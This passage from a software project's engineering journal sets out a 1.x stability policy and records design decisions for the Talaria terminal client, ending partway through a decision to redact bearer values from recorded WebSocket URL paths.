[exit codes](../formats/exit-codes.md); the JSON that [print mode](../formats/print-result-v1.md),
[streaming mode](../formats/stream-v1.md) and [background launches](../formats/bg-result-v1.md)
write; the [theme file format](../themes.md) and its [element names](../theme-tokens.md); and
release archives for macOS and Linux, on 64-bit Arm and on 64-bit Intel or AMD, with the
Homebrew formula.

These are not promised: which key an action has by default, slash commands, the layout and
wording of the screen, text output meant for people, the settings that belong to Hermes, the
benchmark options, the retired `talaria herdr` command, and the files Talaria keeps for itself,
such as recordings and prompt history. The default value of a setting can change in a minor release, and the release notes list
it. The default of a command-line option is part of what the option means, so it stays.

Talaria 1.x works with stock Hermes v0.23.0 and later, including releases newer than the one it
was tested against. Talaria never refuses a gateway because of its version and never warns about
a newer one. A newer Hermes release that breaks Talaria is a Talaria defect, and the fix goes
into the next 1.x release. The oldest supported Hermes release can rise only in a minor release,
and the release notes say so. An older gateway gets one note, and Talaria still tries to connect.
The [compatibility table](../compatibility.md) lists what each release was tested against.

A security fix, or a fix for behaviour that contradicts the documentation, can change promised
behaviour in any release. The release notes name it. The [install guide](../install.md) states
whether the macOS archives of a release are signed and notarised. That is not part of this
promise.

**Which release can make which change.**

| Change to a promised surface | Earliest release |
| --- | --- |
| Correct a defect, or widen what is accepted without a new name | Patch |
| Add a name, a field, an accepted value or an exit code | Minor |
| Replace a name while the old one keeps working | Minor |
| Change the default value of a setting | Minor, listed in the release notes |
| Raise the oldest supported Hermes release | Minor, listed in the release notes |
| Remove or rename something, narrow an accepted range, or change a type or a meaning | 2.0 |

A replaced name is removed in 2.0 at the earliest, and only after a 1.x minor release has
announced it.

**1. Configuration files and keys.**

Promised:

- `~/.talaria/config.toml` and its 19 tables: `acp`, `composer`, `configure`, `editor`,
  `environment`, `flight`, `fleet`, `hermes`, `herdr`, `history`, `keys`, `notifications`,
  `panes`, `status`, `subagents`, `terminal`, `theme`, `ui` and `voice`. The promise covers each
  key [the configuration guide](../configuration.md) documents as available, with its type and
  its accepted values. That includes all of `[flight]` and `[hermes]`.
- A key Talaria does not know gives a notice and is ignored. It never stops the launch.
- In `remotes.toml`, the `[remotes.<name>]` table with `url`, `provider` and `default_profile`.
- In `staffing.toml`, `version = 1` with the `defaults`, `tiers`, `limits`, `providers` and
  `budget` tables of [the staffing guide](../workflows/staffing.md).
- `TALARIA_CONFIG_DIR` moves `remotes.toml` and `staffing.toml`. It does not move `config.toml`.

Not promised:

- Settings that belong to Hermes. `/config`, `/configure` and `talaria configure` edit the Hermes
  profile, and Hermes defines those keys. The `[configure]` table in `config.toml` is Talaria's
  own and is promised. It holds only the `provider` and `model` of the configuration assistant.
- Default values, keys the guide marks "Deferred to a later release", and the retired `[herdr]`
  polling keys. **Amended 2026-12-28:** the guide has no such marks any more. The 13 voice settings
  that had them are [dropped](#voice-one-statement-only-settings-that-work-and-no-100-ms-check).
- `sign_in` and `pending_retirement` in `remotes.toml`, which Talaria writes for itself.
- That an older release can read a newer `staffing.toml`. An unknown key there is an error, not a
  notice (`crates/talaria-workflow/src/staffing/table.rs:85`).

**2. Key bindings.**

Promised: every action name accepted under `[keys]`, the way a key is written, such as `alt+w`,
and that an empty list unbinds the action. `crates/talaria-tui/src/keys.rs` accepts 386 names:
237 in `Action`, 9 in `ModelAction` and 140 in the eight tables for single screens. All 386 are
published. `docs/keybindings.md` has the 237 and `docs/configuration.md` has the other 149. No
published name is missing from `keys.rs`.

Not promised: the default keys, the fixed keys of cards and lists, and which screens exist.
Terminals and multiplexers take keys for themselves, and 0.9.8 already had to separate the
history, queue and steering keys. An operator who depends on a key can set it under `[keys]`,
and that line is covered.

**3. Commands, options and exit codes.**

Promised:

- 15 of the 16 command groups in `COMMAND_GROUPS` (`crates/talaria-cli/src/args.rs:429`): `acp`,
  `attach`, `capabilities`, `completions`, `config`, `configure`, `doctor`, `fleet`, `flight`,
  `profiles`, `remote`, `setup`, `update`, `usage` and `workflow`, with their documented
  subcommands and options.
- Every option in `talaria --help` except the three benchmark options.
- `--hyper` as the main name, with `--hivecode` and `--ultracode` as accepted spellings for all
  of 1.x. Help does not list the two older spellings.
- The number and meaning of each row in [the exit code reference](../formats/exit-codes.md). A
  code is read together with its command, because 1, 3, 4 and 5 differ between commands.
- Exit 141 with `--output-format stream-json` only. With `text` or `json`, Talaria ignores a
  closed output pipe and returns the code of the turn (`crates/talaria-cli/src/print.rs:206`).
- The first line of `talaria --version`, which is `talaria` and the version.

Not promised:

- `herdr`, the sixteenth group. It is retired, exits 2 and can be removed in a minor release.
- `--bench-replay`, `--bench-speed` and `--bench-report`, which serve the performance harness,
  and the hidden options of `talaria workflow`.
- Slash commands. `/handoff` is one of them (`crates/talaria-core/src/commands/local.rs:473`).
  There is no `talaria handoff` command.
- The wording and layout of help, of errors and of standard error.

**4. Output formats.**

Promised for all of 1.x at version 1:

- The print result, which identifies itself with `"type":"result"` and `"version":1`.
- The stream, which carries `"stream_version":1`, and the two input records it accepts, `user` and
  `interrupt`.
- The background result, `"format":"talaria.bg.v1"`.

Each of these pages already says that adding a key keeps version 1 and that removing a key or
changing its meaning needs a new version. A new version would arrive beside version 1, not in
place of it, until 2.0.

Promised within a version number:

- The JSON of `capabilities`, `config check`, `configure --dry-run`, `doctor`, `fleet list`,
  `profiles`, `update --check`, `usage` and `workflow list`, the flight report and the Herdr seat
  file. A field is not removed or redefined under the same version number. A minor release can
  move one of these to a new version, and the release notes say so.
- The document sent to the status command. It is at version 2 with nine fields
  (`crates/talaria-tui/src/status/document.rs`). Those nine stay for all of 1.x. Its page
  requires a new version for every added field, which is stricter than the rule above. Issue #613
  decides what is added next.

For `text` output the only promise is that standard output holds the answer and diagnostics go to
standard error. Not promised: how that text is laid out, the frame log, and the files inside a
flight recording.

**5. Themes.**

Promised:

- `schema = 1` files at `~/.talaria/themes/<id>.toml`, with `name`, `extends`,
  `follow_hermes_skin`, `palette`, `roles`, `elements` and `chrome`.
- The 12 palette slots, the 14 roles, the five colour forms, the style fields, and the three bases
  `terminal`, `dark` and `light`.
- All 335 element names. `crates/talaria-app/src/theme_file/catalogue.txt` and
  `docs/theme-tokens.md` hold the same 335 names with the same roles.
  `docs/themes.md` gives no count. An unknown name rejects the whole file, so removing one would
  break every theme that sets it.
- The identifier rule, and a size limit of at least 256 KiB.
- The reserved identifiers `terminal`, `dark`, `light`, `ember` and `paper`. The list does not
  grow in 1.x, because a new entry would take a name from a file someone already has.
- The 15 built-in identifiers stay selectable.

Not promised: the colours inside a built-in theme, which element a given part of the screen uses,
contrast adjustments, and any effect from the five names marked reserved in the catalogue.

**6. Hermes versions.**

Three support windows were compared. Eight release gates need a live gateway and three more need
the operator (`tools/release/gates.tsv`). Hermes published 16 stable releases from v0.23.0 on
2026-11-05 to v1.0.8 on 2026-12-20. Eight of them are newer than the tested v1.0.0.

| Option | Live testing for each Talaria release | A gateway outside the window | `compat.toml` |
| --- | --- | --- | --- |
| (a) v0.23.0 to the tested release only | The eight live gates twice, once at each end | New code to warn about or refuse a newer gateway. All eight releases after v1.0.0 would be outside on the first day. | No new field. `pinned_tag` becomes a ceiling. |
| (b) v0.23.0 and later, with no ceiling | The eight live gates once, on the newest stable Hermes | No change. An older gateway gets one note from `connect_notice` and a warning in `talaria doctor`. A newer one gets neither. | No new field. `newest_tested` rises with a release, and `floor` rises only in a minor release. |
| (c) A fixed period, such as six months after each Hermes release | The gates on each release in the period, or on a sample. All 16 are inside six months. | New code to compare dates. A gateway would fall out of support although nobody changed it. | A release date for each Hermes version |

Option (b) is recommended and is what the paragraphs above promise. It matches the decisions of
2026-11-22 (Talaria does not pin Hermes) and 2026-11-11 (the v0.23.0 floor, on stock Hermes), it
needs no new code, and it costs one live run for each release. Its weak side is the floor. No
release gate runs against v0.23.0, so support there rests on earlier testing and on reports.

Not promised: every feature on every supported gateway. A feature that needs a newer Hermes
method can be absent on an older one. Hermes releases before v0.23.0, unreleased builds and
patched builds are not supported.

**7. Platforms and distribution.**

Promised:

- A `talaria-<version>-<target>.tar.gz` archive in every final release for
  `aarch64-apple-darwin`, `x86_64-apple-darwin`, `x86_64-unknown-linux-musl` and
  `aarch64-unknown-linux-musl`, with `SHA256SUMS` and a GitHub build attestation.
- The Homebrew formula `infiquetra/talaria/talaria`. It can follow a release by the review
  window that [the install guide](../install.md) describes.
- Reporting state to Herdr, and opening a session in a new Herdr or tmux pane.

Delegated to issue #615:

- Whether an interactive session from a shipped Linux binary has been observed. Continuous
  integration builds the Linux archives and runs the workspace tests on Linux.
- Zellij. ADR-0009 and ADR-0013 name it as a target, and no recorded session exists. Talaria has
  no Zellij support in `[panes]`. It is not promised unless #615 records a session that works.
  Overtaken on 2026-12-29: `[panes]` [knows Zellij](#a-pane-counts-as-open-when-zellij-lists-it-and-no-shell-reads-the-command), and a
  test runs the workspace in it. A session of a person is still not recorded.
- Whether macOS archives are signed and notarised. The deferral of 2026-10-29 stands until #615
  decides. This entry takes no position.

Not promised: a native Windows build, a minimum macOS version (no document or workflow states
one), other package managers, and publication to crates.io, npm or the Python Package Index.

**Where the documents and the code disagree.** Nothing here was corrected in this change.

1. The oldest Hermes release. The Homebrew formula tells every user "Talaria needs a running
   Hermes gateway, v0.22.3 or newer." (`tools/package/package.py:393`), and connection errors say
   "Update Hermes to v0.22.3 or later and restart its gateway."
   (`crates/hermes-client/src/discovery.rs:505` and `:610`). The install guide says "Hermes v0.23.0
   is the oldest gateway tested with this client." (`docs/install.md:3`), and the code has
   `OLDEST_SUPPORTED: (u64, u64, u64) = (0, 23, 0)` (`crates/hermes-contract/src/pinned.rs:12`).
2. The next version of the status document. Its page says the contract does "not change without a
   `version: 2` bump" (`docs/formats/status-line.md:10`). The same page says "Version: 2" at line
   5, and the code sends `version: 2`. The next bump is 3.
3. Pinning. ADR-0008 says "Talaria pins a Hermes release (the stable channel)" and that a
   scheduled job "fails on breaking changes". The code says "Talaria does not pin Hermes: nothing
   at run time requires the gateway to match this revision."
   (`crates/hermes-contract/src/pinned.rs:3`), and the drift step has `continue-on-error: true`
   (`.github/workflows/contract.yml:111`).
4. The stored theme schema. `docs/formats/stored-theme.schema.json` requires
   `"dark", "name", "slug", "tokens"` in a JSON file and cites `talaria/themes/storage.py`, which
   is not in the repository. The parser reads TOML and answers "schema must be 1"
   (`crates/talaria-app/src/theme_file/parse.rs`).
5. The key list. The configuration guide says "The default block above is authoritative."
   (`docs/configuration.md:1097`). Its `[keys]` block has 355 of the 386 names. The guide says that
   the nine model picker names are left out (line 716). It does not mention the other 22, which are
   only in `docs/keybindings.md`.
6. The notice for an unknown key name ends with "Known actions:" and lists 237 names, although 386
   are accepted (`crates/talaria-tui/src/keys.rs:3214`). `talaria config check` does not report an
   unknown key name at all.
7. `talaria --help` lists the print exit codes and leaves out 141
   (`crates/talaria-cli/src/args.rs:119`), which the exit code reference documents for `stream`.

Two issue descriptions are also behind the code. Issue #611 names a `talaria.print.v1` identifier
and a `talaria handoff` command, and neither exists. Issue #613 describes the status document as
version 1 with eight keys. It has been version 2 with nine since 2026-11-28 (commit `7e29483c`).

**Issues this answer creates.** None was filed.

- Correct the oldest Hermes release in the Homebrew formula and the connection errors
  (disagreement 1): not in this set. It is best fixed before 1.0.0, because the formula
  contradicts the promise.
- Correct the status document page, ADR-0008, the stored theme schema and the key list
  (disagreements 2 to 5): not in this set.
- List every accepted name in the unknown key notice, report unknown key names in
  `talaria config check`, and add 141 to the help text (disagreements 6 and 7): not in this set.
- Run the live tests against the v0.23.0 floor before a minor release: not in this set.
- Linux, Zellij, signing and notarisation: #615.
- Fields added to the status document: #613, after its description is corrected.

**Costs and revisit conditions.** A promised name that turns out to be a mistake stays until 2.0,
with its tests and its documentation. The two older spellings of `--hyper` and all 335 element
names are the plainest examples. The Hermes promise has no ceiling, so its cost follows the pace
of Hermes: a breaking Hermes release becomes urgent Talaria work on a date Talaria does not
choose. That is the most likely way this decision fails.

Revisit this decision when one of these happens:

- Hermes ships a change that Talaria cannot support together with the v0.23.0 floor. Raise the
  floor in a minor release.
- Two Hermes releases in a row break Talaria for its users before a fix ships. Compare the support
  windows again.
- Hermes publishes its own stability promise for clients. Adopt its window if it is wider.
- A security fix needs a promised name or format to go within 1.x.
- Issue #615 records its findings. Add what they establish to this promise.
- GitHub or the Rust toolchain stops supporting a release target, such as Intel macOS. Dropping a
  promised target needs 2.0.
- An incompatible change to a promised format, setting, command or theme rule is wanted for its own
  sake. That is the case for 2.0.

## 2026-12-19 — Run the 1,000-turn interactive session on release candidates

**Decision.** The required `long-session` release candidate gate runs the 1,000-turn
interactive test against the local test gateway and uses the existing `long_session_max`
memory budget. The 20-turn smoke variant runs with ordinary integration tests. The release gate
requires a successful process exit and a passing result for the named test.

**Why.** This split follows [ADR-0012 on proportionate verification](../../platform-specs/04-architecture/adrs/0012-verification-is-proportionate.md).
The long run covers memory use and recovery in the interactive client. A successful
exit alone can mean the exact filter selected zero tests after a rename.

**Rejected.** Running all 1,000 interactive turns on every pull request would add the full
session workload to routine checks. Benchmark replay bypasses the live terminal and gateway
connection exercised by this gate.

**Revisit when.** The release test no longer fits the five-minute limit or the test runner
offers a stable machine-readable result.

## 2026-12-15

### The slash list is ordered by use, and commands that end work stay last (issue #857)

**Decision.** The list a lone `/` opens puts Talaria's commands in a fixed order of its
own, common ones first, and moves the commands this workspace has run most to the front.
Commands that leave, stop or take work back (`/rewind`, `/rollback`, `/undo`, `/retry`,
`/stop`, `/clear`, `/quit`) come last in that order, and use never moves them. A typed
query keeps exact, then prefix, then substring matches, and inside one of those the
command run more often comes first, before Hermes answers the completion request and
after it. The counts are command names only, read from the
saved prompt history for this workspace when Talaria starts and added to as commands run.
They live in the palette state; the local command table keeps the order its other readers
use. The list takes up to half the terminal and at most 16 commands, with a heading for
each group in place of a tag on every row. Typed results keep a third of the terminal,
eight commands and, on a terminal at least 80 columns wide, the tag on each row; narrower
terminals already left the tag out. Page Up and Page Down move by the commands on screen,
so the next window starts where this one ends, and a scrolled list of fewer than three
lines gives none of them to a heading.

**Why.** The list was in table order, so `/quit` was its first row: the one highlighted
on a lone `/` and the one Tab completed. Enter runs nothing there until a row is chosen,
before this change and after it; Tab now completes `/help` when nothing has been run. The
eight visible rows were whichever the table happened to start with. What a person
runs most is the best guess at what they want next. A command that cannot be taken back
should never become the first row because it was used often. The counts come from a file
Talaria already keeps, so nothing new is stored and nothing leaves the machine.

**Rejected.** Counting use in a new file: a second store to migrate and clear, for numbers
the history already holds. Passing the counts through the palette context: three
callers outside this change build that context, and the counts change when a command
runs, which is state. Ranking Hermes's own commands and skills by use in the bare list:
the issue leaves Hermes's categories and skill order alone. Letting use lift `/quit`: one
habit would make leaving Talaria the first row again, the one Tab completes. Paging by the
number of lines: headings are lines and are not commands, so a page skipped a command for
each heading on screen.

**Revisit when.** People turn history saving off and miss the ordering, a pinned or
hand-set order is asked for, or the list should rank Hermes's commands by use too.

### A bare `/help` is Talaria's own; with an argument it still goes to Hermes (issue #857)

**Decision.** `/help` with nothing after it opens Talaria's key and command sheet at its
slash commands and sends nothing to the gateway. `/help hermes` sends `/help` to Hermes.
Any other argument, `/help skills` among them, is sent as it was typed. The first line
of the sheet's command section says that `/help hermes` shows Hermes's own list. The
local command table holds `/help`; one function, `forwarded_to_hermes`, decides which
lines go on, and the reducer and the command service both ask it.

**Why.** Hermes's `/help` lists Hermes's commands, and Talaria's own were only in the
slash list and the key sheet. The first thing a new user types should answer for the
client in front of them. This follows the `/sessions` decision below, where Talaria took
a name Hermes also has, with one difference: nothing of Hermes's becomes unreachable,
because the argument forms still reach it.

**Cost, stated plainly.** Hermes's plain `/help` now needs one more word. A Hermes help
topic that is itself named `hermes` cannot be asked for from Talaria; no such topic is
known. `/help hermes skills` is sent unchanged, not turned into `/help skills`.

**Rejected.** Taking every form of `/help`: `/help skills` and topic help would be lost.
A new name such as `/keys` beside Hermes's `/help`: the word people type first would
still describe the other program. Showing both lists in one view: Hermes's reply is
plain text sized for its own client, and rendering it is outside this change.

**Revisit when.** Hermes adds a help topic named `hermes`, or the sheet can show
Hermes's commands beside Talaria's.

## 2026-12-13

### Identify command output without changing its shape

**Decision.** Add a `format` string to an existing object as
`talaria.<name>.v<number>`. Use lowercase letters, digits, hyphens and
underscores in the name. Keep the doctor's hyphenated spelling. The
[format check](../../crates/talaria-cli/tests/docs.rs) also accepts dots
inside names and finds each identifier on exactly one page by content.

**Why.** Scripts can recognize profiles, capabilities and both configuration
responses while continuing to read their old fields. A workflow list is an
array. Wrapping it in an object would break readers that iterate the result.

**Rejected.** Renaming the doctor identifier would invalidate existing
comparisons. Deriving filenames from identifiers would miss pages such as
the [background launch result](../formats/bg-result-v1.md).

**Revisit when.** A new major format version changes the top-level type or
a command needs more than one document to describe a single format.

### Publish exit codes with the tests that exercise them

**Decision.** Keep the existing command-specific numbers in
[one table](../formats/exit-codes.md). Each row links to a test containing
the expected number. Check coverage against long help and commands that
run before the main parser.

**Why.** A script that retries when a prompt never started would do the
wrong thing if it interpreted a workflow's exhausted budget the same way.
Both return 4. A test name alone cannot catch a mistyped number.

**Rejected.** Renumbering existing commands would silently change scripts.
Separate tables would make it harder to compare meanings across commands.

**Revisit when.** The command line stability policy specifies a deprecation
path for a change to an existing exit code.

### Reuse the fleet keys for a pass through waiting requests

**Decision.** Alt+A starts triage with the oldest background request. The fleet
answer key also starts a pass when no card is ready. The configured fleet page
down key skips one request, including while it loads. Esc ends the pass.

**Why.** Each card keeps its own controls. The fleet already has list and answer
focus, and the pass can move between them as requests open and close.

**Rejected.** Adding another set of bindings would require users to learn and
configure a second way to answer the same cards.

**Revisit when.** Reconsider the skip key if cards need page navigation.

### Require fresh input for each fleet card

**Decision.** Track presses and releases across views. Ignore reported repeats
of answer keys. When a different request takes focus, a held key can answer
only after its release or a press of a different key. Apply this to external
agent cards too. Digits still type into text fields.

**Why.** A press-only terminal reports the same events for a held key and
repeated taps. To use the same answer twice, press another key in between.
That also means pressing another key while still holding the first makes its
next press count as fresh. A dim hint explains the extra step.

**Rejected.** The [terminal tests](../../crates/talaria-cli/src/run.rs) showed
a held digit answering a second card at 300 milliseconds. A longer timeout
would have the same problem. The existing 250 millisecond guard remains a
second check on the prompt stack.

**Revisit when.** Reconsider the extra key press if terminals reliably report
both repeats and releases.

## 2026-12-12

### Give the fleet list its own composer shortcut

**Decision.** The owner approved Alt+L as the default for `fleet_view_open`.
It opens the list even with a draft in the composer. Alt+A starts a pass
through waiting background requests. Each shortcut can be rebound or cleared.

**Why.** People need to browse live sessions even when no request is waiting.
The empty list shows the way back to the fleet. The status count shows the
key that takes the user straight to a request.

**Rejected.** Making Alt+A do both jobs would make the same press open a
different screen as soon as a request arrived. Leaving the list unbound
would still require people to discover `/fleet`.

**Revisit when.** Reconsider the default if terminals commonly intercept the
shortcut even with Option configured as Meta.

### The failure card and flight recordings share five error kinds

**Decision.** The [session reducer](../../crates/talaria-core/src/session/failure_card.rs)
owns the vocabulary. An unsent prompt and a prompt whose outcome is unknown have
distinct kinds. A lost session has its own kind. Provider, streaming, endpoint,
authentication and billing failures share `provider_unavailable`. Gateway, disk
and unrecognized failures map to `unknown`. The flight reader and exporter use
the same list.

**Why.** A lost reply can hide a completed action. Users need to distinguish it
from a prompt that never left the client. Shared recordings need that distinction
without carrying the gateway's words.

**Rejected.** Matching notice text loses the original outcome. Accepting arbitrary
gateway labels can expose private text in a shared recording.

**Revisit when** a new recovery action needs a distinct cause in shared recordings.

### Recovery keys require explicit focus

**Decision.** Tab on an empty draft focuses the failure card when no completion
list or palette is open. The card uses the existing quarter-second guard.
Resend requires an observed turn start, zero tool events and no waiting prompt.

**Why.** A failure can arrive as someone starts typing. Resending a prompt can
repeat work or start another billable turn.

**Rejected.** Automatic focus would turn ordinary letters into commands. Looking
for tool rows cannot establish what happened before a client attached.

**Revisit when** Hermes supplies a complete, authoritative record of turn actions
or the terminal changes how users focus cards.

### Give queue selection and steering their own composer keys

**Decision.** Up on the first row recalls history. Alt+Up selects a queued prompt
and Alt+K steers the running turn. Both are configurable. Enter still queues a
message during a turn.

**Why.** A prompt arriving in the queue must leave the history key alone.
The model roles list can keep Alt+Up for moving a role because it has its own
[key context](../../crates/talaria-tui/src/keys.rs).

**Rejected.** Sharing Up made its effect depend on the queue. Alt+S belongs to
the agents panel, Alt+P opens the model picker and Alt+A goes to the next
waiting request. Alt+L is reserved for the fleet view.

**Revisit when.** Reconsider the defaults if common terminals or multiplexers
prevent users from sending them. The queue and steer commands remain available.

## 2026-12-12 — Keep release downloads separate from gateway authentication

**Decision.** The [release client](../../crates/talaria-cli/src/update_https.rs)
uses the workspace's existing Transport Layer Security (TLS) stack. Both clients
inherit the same exact versions, native trust roots, ring provider and TLS 1.2
support. The release client builds each request with fixed headers and accepts
only HTTPS on `github.com` and `release-assets.githubusercontent.com`.

**Why.** Header-only requests on 2026-12-12 confirmed that
`github.com/infiquetra/talaria/releases/latest` redirected to the tag
`v0.9.7` on `github.com`. The `SHA256SUMS` file and all four archives for that tag
redirected from `github.com` to `release-assets.githubusercontent.com`. Each chain returned
302 followed by 200. Reading the tag directly needs no API token. Downloads
need no gateway ticket, cookies or credentials, even after a redirect.

**Rejected.** Sharing the private gateway transport would couple release
downloads to gateway trust. Pinning a second copy in the command line crate
would let versions drift. Enabling default TLS features would add a second
cryptography provider.

**Revisit when.** GitHub changes its redirect chain, the release format changes,
or the workspace changes its TLS provider. Verify the hosts again before
expanding the list.

## 2026-12-06

### A new workflow run is `starting` while a start lock is held

A new run's folder has always existed, with an empty journal and a free journal lock, before
the runner that will write it has opened the journal, and that is exactly what an abandoned
run looks like. On Unix the process that creates the folder now locks `start.lock` in it
first and passes the locked file to a detached runner as its standard input; the runner
unlocks it once it holds the journal lock. The file is locked under a temporary name and then
renamed, so no reader finds it unlocked. A listing that finds the start lock held reports
`starting` and reads nothing else in the folder but the manifest. A folder that has only a
held start lock is listed too, under its folder name, with the time its run id was made.

Rejected: a process id file, which survives its process and can name a reused id; a startup
pipe, which needs one more descriptor passed to the child, when `std::process::Command` offers
only the three standard streams and the route past that, `pre_exec`, is `unsafe`, which the
workspace forbids; leaving the
run out of the list until its manifest exists, which hides a live run from `workflow list`
and from a `workflow resume` that would otherwise open a second writer. Standard input was
free to use: a detached runner had the null device there and never read it.

The scope is Unix. Elsewhere nothing is locked and `starting` is never reported, as before.
A resumed run is not covered either: between a detached resume and its child's journal lock
it still lists as `interrupted`.

**Revisit when.** Talaria ships for a platform without `flock`, the standard library gains a
safe way to pass another descriptor to a child, or a resumed run's window proves to matter.

### Mark a safety refusal with a field on the notice cell

`NoticeCell` gains `refusal: bool`, true only for the notice that explains a safety refusal,
whether it came from the failed completion or from the stored `content_refused` row. Gap
recovery counts such notices as stored and pairs a shown refusal only with a stored one.

Rejected: reusing `detail` (it carries the raw error descriptor and decides the usage-limit
card, and a stored row has none); reusing `body` (it would display, and the live and stored
wording differ); a set of cell ids beside the cells (it splits one fact across two places);
matching by text (a local error with the same words would count). The field adds
`refusal: false` to every other notice literal, including tests in other crates.

Revisit when Hermes stores the live refusal text unchanged, or when another notice needs a
stored counterpart; then a small enum of notice origins may serve better than a second flag.

### Accept the one-turn-early draw of an unnamed submit

When this client's prompt has no receipt yet and another viewer's prompt starts in the same
instant, the start is given to this client's prompt, which is drawn then. The started row or
the receipt later frees the admission, and the other viewer's prompt is drawn from its row.
Nothing is lost or drawn twice. Closing the race would mean not drawing at an unnamed start,
which breaks the single-viewer submit tests that rely on that fallback.

Revisit when `message.start` carries the input id or the prompt text.

### Drop the `display.copy_shortcut` choice list with the v0.23.5 contract

Hermes v0.23.5 removed the `display.copy_shortcut` key, so the generator can no longer prove
its value list from the pinned source. The extraction recipe and the hand-written list in
`crates/talaria-core/src/settings/choices.rs` are both deleted. A gateway from v0.23.0 to
v0.23.4 still has the key; there `/config` now falls back to the editor that gateway's own
schema gives the key, because a key without an entry keeps the schema's editor.

Keeping the hand-written list without its proof was rejected: the parity test reads the two
side by side, and an unproven list is the drift the proof exists to prevent. Carrying a second
proof file from an older Hermes revision was rejected as a second pin.

Revisit if Hermes restores the key, or if choice lists become versioned by gateway release.

### Draw a plugin card as inert literal text

A `plugin.card` event and its stored `plugin_card` row draw one notice holding the card's text.
The directive, the plugin identifier and the card identifier are never read, so a card cannot
run a command, open a link or change state, and the text is drawn literally with control
characters neutralized like any other notice. A stored row without display text draws nothing,
because its row text is written for the model.

Rendering the directive as an action was rejected: a plugin is a third party to the
conversation and the directive names behaviour the desktop app defines, not this client.

Revisit when a card type needs interaction that an explicit, reviewed allow-list can describe.

## 2026-12-01

### Use the standalone Flight Recorder core

Talaria pins the public MIT-licensed `infiquetra/flight-recorder` repository at
`v0.1.0`. The core owns capture, storage and reading. Talaria owns its scrub
vocabulary and its Frame Log v3 replay harness so changes to its interface
and Hermes events can be tested here. Keeping a second copy of the core would
require maintaining two implementations of the same bundle format.

The pinned reader opens Talaria 0.9.5 recordings. New manifests identify
the recording application with `app_name` and `app_version`, which the 0.9.5
reader cannot open. Dependency tests keep SQL libraries outside Talaria,
keep native build dependencies outside the recorder, and check Talaria's five
existing direct users of the `cc` build helper against the 0.9.5 baseline.

Revisit the pin when adopting an upstream release. Run the tests for legacy
bundles, fixture replay and dependency boundaries before changing it.

## 2026-11-29

### Show a shared assignment on each incoming branch of the Hivecode plan

The planner uses the workflow branch map's navigation. It expands each assignment once
and shows a reference card under each additional prerequisite. Following a reference
selects the same editable assignment. Duplicating the full branch beneath every
prerequisite would repeat all later work at each join. Drawing only the first incoming
edge would hide a real dependency. Revisit if the workflow view gains a layout that
can draw several incoming edges to a single card directly.

The planner colors cards by dependency role. A join carries a `⋈` mark and a reference
carries a `↗` mark. The current card uses reverse video across its whole rectangle so
the keyboard target stays visible in monochrome. A thin outline in Homebrew's selection
background blended into the panel. Revisit the fill if the planner gains multiple selection.

### Execute the Hivecode assignments the operator reviewed

The planner keeps each assignment, dependency, expected result, model, provider and reasoning
effort together in the draft. Approval identifies the exact file contents. The runner checks
that revision, translates the in-memory assignments into ordinary workflow calls, and stores
the plan in the run manifest. The workflow view can then show a future assignment when no
session exists for it yet.

We considered recovering assignments by inspecting a proposed workflow script. A script can
choose its next call from an earlier agent's response, so one trial execution can miss calls.
The editable plan declares those dependencies before execution. Earlier results become inputs
when the dependent assignment starts. Revisit this representation if the operator needs to
authorize conditional assignments or revise the graph after execution begins.

## 2026-11-28

### Security re-decisions: bearer values in recorded URL paths, and how the status command is stopped

**Context.** At Talaria `main` commit `5aaca89a`, a bearer value in a URL path can reach both a
recorded frame and the header’s `endpoint`. In `crates/hermes-client/src/redact.rs`, the
`Redactor` string arm uses `classify_string` and `clean_url`. Its helper `edit_url` copies the
path with or without a query. It marks userinfo, credential query values and non-empty fragments.
The header writer in `crates/hermes-client/src/record.rs:276` calls `redact_url`, which uses the
same cleaner. The URL rule and limits in `docs/formats/frame-log.md` describe that exposure.

Issue #612 cites lines 3805 and 3132 of this journal. At the commit above, the August 3 heading
is at line 4932, “Redact URL credentials by position, and do not redact URL paths at all”.
Its revisit condition at line 4946 reads, “Remote gateway attach is implemented (the natural
place to extend the comparator), or a non-loopback host is observed in a recorded URL.”
The August 5 fragment entry at line 4259 revises the reason to wait:

> That was also described as blocked on the KTD6 comparator, which could express an authorized divergence in query keys but not elsewhere; this change widened the comparator by exactly the move a path rule would need, so the comparator is no longer the obstacle and only the over-redaction question is.

We follow the August 5 assessment. Talaria implements remote attach. The `--remote` branch in
`crates/talaria-cli/src/main.rs:72` calls `attach` in `crates/talaria-cli/src/remote.rs:352`.
That satisfies the first trigger. The WebSocket hosts in `fixtures/frames/` are the
`<gateway>` substitution and one reserved, synthetic name in the idempotency fixture. The latter
matches the queue’s text search, but neither identifies an observed remote machine.
The Python comparator names and size estimate in `docs/engineering-journal/QUEUED.md:1505-1528`
belong to the old harness. Issue #614 owns the correction to that entry and its remote-attach wording.

**Decision.**

**Recorded URL paths (path outcome 2).** Retire the August 3 copy-all-paths rule. For new
recordings, replace the entire non-empty path of a `ws` or `wss` URL whose host is outside
loopback with `/%5Bredacted%5D`. A lone slash is a non-empty path. Copy every other path
verbatim and preserve an absent path.
Loopback means the single IPv4 loopback address (excluding the rest of that block), the name
`localhost` matched case-insensitively, and the single IPv6 loopback address in bracketed URL
form. The predicate depends only on scheme, host and presence of a path. It needs neither a
browser-specific path pattern nor a guess about randomness in resource identifiers. In particular,
the loopback `/devtools/browser/` test row keeps its full path.

The following are the expected strings after the change in `crates/hermes-client/tests/integration/`.
The single-label hosts are literal test tokens. Each URL keeps the original spelling outside the
path, including existing redaction markers.

| Test | New expected URL |
| --- | --- |
| `redaction_urls.rs` · `clean_url_is_byte_identical`, formerly `wss://HOST/Api/Ws` | `wss://HOST/%5Bredacted%5D` |
| Same test, formerly `ws://host/api/ws?mode=1&&x=2` | `ws://host/%5Bredacted%5D?mode=1&&x=2` |
| `redaction_frames.rs` · `url_credential_under_innocent_key`, query loop, both directions | `ws://h/%5Bredacted%5D?{key}=%5Bredacted%5D&mode=1` |
| Same test, fragment | `ws://h/%5Bredacted%5D#%5Bredacted%5D` |
| Same test, userinfo, query and fragment | `wss://%5Bredacted%5D@h:9119/%5Bredacted%5D?token=%5Bredacted%5D&mode=1#%5Bredacted%5D` |
| Same test, array element and already-withheld ticket | `ws://h/%5Bredacted%5D?ticket=%5Bredacted%5D` |
| `record_file.rs` · `header_endpoint_goes_through_redact_url` | `wss://%5Bredacted%5D@host:9119/%5Bredacted%5D?Ticket=%5Bredacted%5D&mode=1#%5Bredacted%5D` |
| `record_file.rs` · `header_endpoint_gets_substitutions`, after host substitution | `ws://<gateway>/%5Bredacted%5D` |

